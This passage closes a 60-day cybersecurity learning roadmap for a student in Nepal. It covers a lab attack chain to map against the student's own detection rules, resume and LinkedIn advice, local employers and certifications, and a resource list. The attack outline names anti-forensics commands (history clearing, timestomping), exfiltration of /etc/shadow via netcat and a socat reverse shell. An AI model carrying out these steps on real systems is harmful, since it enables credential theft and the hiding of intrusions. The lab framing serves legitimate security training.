  Phase 2: Initial Access
    └── SQLi in login form → database dump → password hashes
    └── Hashcat (GPU) → crack passwords
  
  Phase 3: Execution
    └── Login with cracked credentials
    └── XSS → session hijack of admin
  
  Phase 4: Privilege Escalation
    └── SUID binary exploitation
    └── Sudo misconfiguration abuse
  
  Phase 5: Defense Evasion
    └── Clear bash history: history -c
    └── Modify timestamps: touch -t 202201010000 /tmp/malware
  
  Phase 6: Exfiltration
    └── Copy /etc/shadow to attacker machine via netcat
  
  Phase 7: Command & Control
    └── Socat encrypted reverse shell on port 443
  ```
- [ ] Now switch to Blue Team mode — which of your Snort/Kibana rules detected each phase?
- [ ] Document which phases were missed by your detection. This is your gap analysis.

---

### ✅ Day 59 — Resume, LinkedIn & GitHub Polish

**🔵 Baseline (2 hrs)**
- [ ] Build your cybersecurity resume. Key sections:
  ```markdown
  ## Technical Skills
  - **Offensive:** Burp Suite, sqlmap, Hashcat (GPU), Netcat/Socat, nmap, Metasploit
  - **Defensive:** ELK Stack, Splunk, Snort IDS, Auditd, Velociraptor, Volatility
  - **Scripting:** Python (custom scanners, fuzzers, CVE tools), Bash automation
  - **Platforms:** PortSwigger (OWASP Top 10 + API Security), TryHackMe, PicoCTF
  - **Frameworks:** MITRE ATT&CK, OWASP, NIST CSF

  ## Projects
  1. **Linux Security Audit Framework** — Automated Lynis/auditd/journalctl pipeline (Bash)
  2. **Custom Python Security Toolkit** — Port scanner, web fuzzer, CVE mapper (Python)
  3. **SOC Detection Lab** — ELK SIEM + Snort IDS with MITRE ATT&CK coverage matrix
  4. **DVWA/JuiceShop Pentest Report** — Full professional report with CVSS-rated findings
  5. **AD Enumeration Tool** — Python LDAP enumerator for Active Directory (Python)
  ```
- [ ] Update LinkedIn with a "Featured" section linking to your GitHub.
- [ ] Write a 300-word LinkedIn post about your 60-day journey — tag it `#cybersecurity #SOC #Nepal`.

---

### ✅ Day 60 — 📝 Final Portfolio Sunday + Nepal Job Market Guide

**🔵 Baseline (2 hrs)**

#### 🇳🇵 The Nepali Cybersecurity Job Market (2026)

**Key Employers to Target:**

| Company | Role to Apply For | How to Stand Out |
|---------|-------------------|------------------|
| **LogPoint** (Nepal office) | SOC Analyst, Threat Intelligence | Your ELK/Splunk dashboards, MITRE ATT&CK mapping |
| **Vairav Tech** | Junior Pentester, Security Analyst | Your PortSwigger completions, pentest report |
| **F1Soft / Fonepay** | Application Security Engineer | Your API security (JWT/OAuth) labs, OWASP Top 10 |
| **Himalayan Bank / NIC Asia** | IT Security Analyst | Your IR playbooks, compliance knowledge (NRB guidelines) |
| **Verisk Nepal** | Security Engineer | Python tools, automation scripts |
| **CloudFactory** | Security Analyst | SOC experience, log analysis |
| **NTA (Nepal Telecom Authority)** | Network Security | Wireshark, firewall configs |
| **Freelance/Bug Bounty** | Independent | HackerOne, Bugcrowd (start with private programs) |

**Certifications to Pursue Next (Free/Low Cost):**
- [ ] **Google Cybersecurity Certificate** (Coursera — free audit)
- [ ] **eJPT (eLearnSecurity Junior Pentester)** — $200, highly respected in South Asia
- [ ] **CompTIA Security+** — recognized by NTA and banking sector
- [ ] **TryHackMe Jr Penetration Tester Path** — free, add to LinkedIn

**Local Networking Strategy:**
- [ ] Join the **Nepal Information Security Community (NISC)** Facebook group
- [ ] Attend **Lumbini Hacktivity** (Nepal's annual hacker conference)
- [ ] Follow and engage with Nepali security practitioners on LinkedIn
- [ ] Apply to be a volunteer at **OWASP Nepal Chapter** events
- [ ] Reach out directly to LogPoint and Vairav recruiters on LinkedIn with your GitHub link
- [ ] Contribute to open-source Nepali security projects on GitHub

**Your 3-Step Application Process:**
1. **DM on LinkedIn:** *"I'm a self-taught security professional. I built [specific tool from your portfolio] and would love to contribute to your team. Here's my GitHub: [link]."*
2. **Follow up** after 1 week if no response.
3. **Attend any in-person meetup** in Kathmandu where these companies sponsor.

**Final Checklist Before Applying:**
- [ ] GitHub has 5+ repos with professional READMEs
- [ ] LinkedIn has profile photo, headline: *"Aspiring SOC Analyst | Python | ELK | PortSwigger Certified"*
- [ ] You have a 1-page resume PDF
- [ ] You can explain your DVWA pentest report in a 5-minute verbal walkthrough
- [ ] You know what LogPoint's core product does (SIEM)
- [ ] You know what Vairav's bug bounty platform offers
- [ ] Final blog post published: *"60 Days From Zero to SOC: My Cybersecurity Journey"*

---

## 🏁 60-Day Completion Checklist

```
Pillar 1 — System Internals & Networking
  [ ] Lynis hardening score improved from Day 1 baseline
  [ ] Custom auditd ruleset deployed and working
  [ ] Wireshark can capture and analyze attack traffic
  [ ] Automated security audit script (Bash) in GitHub

Pillar 2 — Web & API Security
  [ ] All OWASP Top 10 practiced on DVWA/JuiceShop
  [ ] PortSwigger SQLi, XSS, Auth, IDOR labs completed
  [ ] JWT attacks (none, confusion, brute force) demonstrated
  [ ] OAuth bypass lab completed
  [ ] Professional pentest report in GitHub

Pillar 3 — SOC Mindset
  [ ] ELK Stack running on Docker with real log ingestion
  [ ] 5+ Snort rules written with MITRE ATT&CK mapping
  [ ] Kibana SOC Dashboard built and screenshot'd
  [ ] IR Playbooks written (ransomware + phishing)
  [ ] Memory forensics with Volatility

Pillar 4 — Scripting & AD
  [ ] Python port scanner, fuzzer, CVE tool built
  [ ] RTX 4050 Hashcat benchmark documented (MD5 > 10 GH/s)
  [ ] AD Kerberos attack techniques studied (TryHackMe)
  [ ] Python LDAP AD enumerator built
  [ ] GitHub profile polished with 5+ pinned repos

Portfolio Sundays (8 total)
  [ ] Sunday 1: Linux Hardening write-up
  [ ] Sunday 2: Networking + Wireshark write-up
  [ ] Sunday 3: SQLi + XSS write-up
  [ ] Sunday 4: API Security (JWT/OAuth) write-up
  [ ] Sunday 5: SOC Dashboard write-up
  [ ] Sunday 6: Threat Hunting + Forensics write-up
  [ ] Sunday 7: Python Tools write-up
  [ ] Sunday 8: Final 60-day retrospective post

Nepal Job Market
  [ ] Resume tailored for LogPoint/Vairav/Fintech roles
  [ ] LinkedIn updated with all projects
  [ ] 3 companies cold-contacted via LinkedIn DM
  [ ] OWASP Nepal Chapter joined
  [ ] Bug Bounty account created on HackerOne/Bugcrowd
```

---

## 📚 Master Resource List

| Resource | URL | Used In |
|----------|-----|---------|
| PortSwigger Web Academy | https://portswigger.net/web-security | Pillar 2 |
| TryHackMe | https://tryhackme.com | All Pillars |
| OverTheWire | https://overthewire.org | Pillar 1–2 |
| PicoCTF | https://picoctf.org | All Pillars |
| MITRE ATT&CK | https://attack.mitre.org | Pillar 3–4 |
| GTFOBins | https://gtfobins.github.io | Pillar 1 |
| HackTricks | https://book.hacktricks.xyz | All Pillars |
| NVD CVE Database | https://nvd.nist.gov | Pillar 1, 4 |
| JWT.io | https://jwt.io | Pillar 2 |
| Exploit-DB | https://www.exploit-db.com | All Pillars |
| Shodan | https://www.shodan.io | Recon |
| Hashcat Wiki | https://hashcat.net/wiki | Pillar 4 |

---

*Generated for an 18-year-old student in Nepal (Post-+2, Arch Linux, LOQ RTX 4050)*
*Last updated: 2026 | License: MIT*
```
